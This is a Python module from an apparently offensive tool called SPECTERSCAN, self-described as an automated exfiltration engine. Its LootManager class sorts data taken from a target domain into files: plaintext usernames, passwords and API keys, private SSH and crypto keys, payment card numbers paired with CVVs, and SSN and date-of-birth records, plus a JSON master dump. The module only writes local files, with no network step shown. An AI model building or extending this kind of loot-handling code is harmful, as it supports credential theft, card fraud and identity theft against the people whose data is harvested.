"""
SPECTERSCAN — Advanced Red Team Loot Carving & Automated Exfiltration Engine (`core/loot.py`)
"""
import os
import csv
import json
import re

class LootManager:
    LOOT_DIR = "loot"

    @classmethod
    def initialize_loot_folders(cls):
        os.makedirs(cls.LOOT_DIR, exist_ok=True)

    @classmethod
    def salvage_and_export_loot(cls, scan_id, target_domain, intel_collection):
        cls.initialize_loot_folders()
        domain_tag = "".join(c if c.isalnum() or c in ("-", "_") else "_" for c in (target_domain or "global_discovery"))
        base_path = os.path.join(cls.LOOT_DIR, f"loot_{domain_tag}_{scan_id}")

        # Extract comprehensive red team vectors with safe defaults
        usernames = intel_collection.get("usernames", [])
        passwords = intel_collection.get("passwords", [])
        emails = intel_collection.get("emails", [])
        cards = intel_collection.get("cards", [])
        cvvs = intel_collection.get("cvvs", [])
        private_keys = intel_collection.get("private_keys", [])
        ssns = intel_collection.get("ssns", [])
        dobs = intel_collection.get("dobs", [])
        api_keys = intel_collection.get("api_keys", [])
        env_secrets = intel_collection.get("env", [])

        # 1. Export Plain Text Credentials & Usernames (`credentials.txt`)
        cred_file = f"{base_path}_credentials.txt"
        with open(cred_file, "w", encoding="utf-8") as f:
            f.write("=== USERNAMES ===\n")
            for u in usernames:
                f.write(f"{u}\n")
            f.write("\n=== PASSWORDS ===\n")
            for pw in passwords:
                f.write(f"{pw}\n")
            f.write("\n=== API KEYS / TOKENS ===\n")
            for ak in api_keys:
                f.write(f"{ak}\n")

        # 2. Export Private Cryptographic & SSH Keys (`private_keys.pem`)
        if private_keys:
            key_file = f"{base_path}_private_keys.txt"
            with open(key_file, "w", encoding="utf-8") as f:
                for pk in private_keys:
                    f.write(f"{pk}\n\n" + "="*40 + "\n\n")

        # 3. Export Financial PANs, Cards & CVVs (`cards.csv`)
        if cards or cvvs:
            card_file = f"{base_path}_financial_records.csv"
            with open(card_file, "w", newline="", encoding="utf-8") as f:
                writer = csv.writer(f)
                writer.writerow(["Card_PAN", "CVV", "Scan_ID", "Target"])
                for idx, card in enumerate(cards):
                    cvv_val = cvvs[idx] if idx < len(cvvs) else ""
                    writer.writerow([card, cvv_val, scan_id, target_domain or "Global"])

        # 4. Export Personally Identifiable Information (SSN & DOB) (`pii_records.csv`)
        if ssns or dobs:
            pii_file = f"{base_path}_pii_records.csv"
            with open(pii_file, "w", newline="", encoding="utf-8") as f:
                writer = csv.writer(f)
                writer.writerow(["SSN", "DOB", "Scan_ID", "Target"])
                max_len = max(len(ssns), len(dobs))
                for i in range(max_len):
                    s = ssns[i] if i < len(ssns) else ""
                    d = dobs[i] if i < len(dobs) else ""
                    writer.writerow([s, d, scan_id, target_domain or "Global"])

        # 5. Export Structured JSON Intelligence Master Dump (`intel.json`)
        json_file = f"{base_path}_intel.json"
        with open(json_file, "w", encoding="utf-8") as f:
            json.dump({
                "scan_id": scan_id,
                "target": target_domain,
                "usernames": usernames,
                "passwords": passwords,
                "emails": emails,
                "cards": cards,
                "cvvs": cvvs,
                "private_keys": private_keys,
                "ssns": ssns,
                "dobs": dobs,
                "api_keys": api_keys,
                "env_secrets": env_secrets
            }, f, indent=4)

        return base_path
